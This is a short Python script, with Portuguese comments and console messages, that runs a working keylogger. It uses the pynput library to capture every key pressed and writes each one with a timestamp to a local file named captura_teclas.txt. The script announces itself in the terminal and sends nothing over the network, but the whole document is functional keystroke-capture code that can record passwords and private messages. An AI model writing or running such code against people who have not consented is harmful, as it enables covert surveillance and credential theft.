from pynput.keyboard import Listener
import logging

# Configura onde salvar o log
log_file = "captura_teclas.txt"

logging.basicConfig(filename=log_file, 
                    level=logging.DEBUG, 
                    format='%(asctime)s: %(message)s')

def ao_pressionar(key):
    # Salva no arquivo .txt
    logging.info(str(key))
    print(f"Tecla capturada: {key}") # Apenas para você ver funcionando

print("Keylogger iniciado... Pressione Ctrl+C no terminal para parar.")

try:
    with Listener(on_press=ao_pressionar) as listener:
        listener.join()
except KeyboardInterrupt:
    print("\n[!] Keylogger parado. Verifique o arquivo captura_teclas.txt")
